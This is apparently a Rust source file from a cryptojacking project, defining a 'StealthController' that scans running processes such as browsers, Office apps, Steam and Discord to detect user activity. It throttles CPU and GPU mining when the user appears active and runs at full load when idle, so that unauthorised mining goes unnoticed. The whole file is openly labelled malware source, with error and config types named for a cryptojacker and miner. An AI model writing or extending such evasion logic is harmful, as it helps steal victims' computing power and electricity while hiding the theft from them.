use sysinfo::{System, SystemExt, ProcessExt};
use crate::errors::CryptojackerError;

#[derive(Debug)]
pub struct StealthController {
    config: crate::config::MinerConfig,
}

impl StealthController {
    pub async fn new(config: crate::config::MinerConfig) -> Result<Self, CryptojackerError> {
        Ok(Self { config })
    }

    pub async fn check_user_activity(&self) -> Result<bool, CryptojackerError> {
        let mut sys = System::new_all();
        sys.refresh_all();

        // Check for active processes that indicate user activity
        let active_processes = [
            "chrome.exe", "firefox.exe", "edge.exe", "safari.exe",
            "word.exe", "excel.exe", "powerpnt.exe",
            "code.exe", "notepad.exe", "explorer.exe",
            "steam.exe", "discord.exe", "zoom.exe"
        ];

        for process in sys.processes().values() {
            let name: String = process.name().to_string().to_lowercase();
            for active_proc in &active_processes {
                if name.contains(active_proc) {
                    return Ok(true);
                }
            }
        }

        // For simplicity, consider user always idle in this basic implementation
        // In a real implementation, you'd track mouse/keyboard activity
        Ok(false)
    }

    pub async fn calculate_optimal_usage(&self) -> Result<(u32, u32), CryptojackerError> {
        let user_active = self.check_user_activity().await?;

        if user_active {
            // Reduce usage when user is active
            Ok((self.config.idle_minimum(), self.config.idle_minimum()))
        } else {
            // Full usage when idle
            Ok((self.config.max_cpu_usage(), self.config.max_gpu_usage()))
        }
    }
}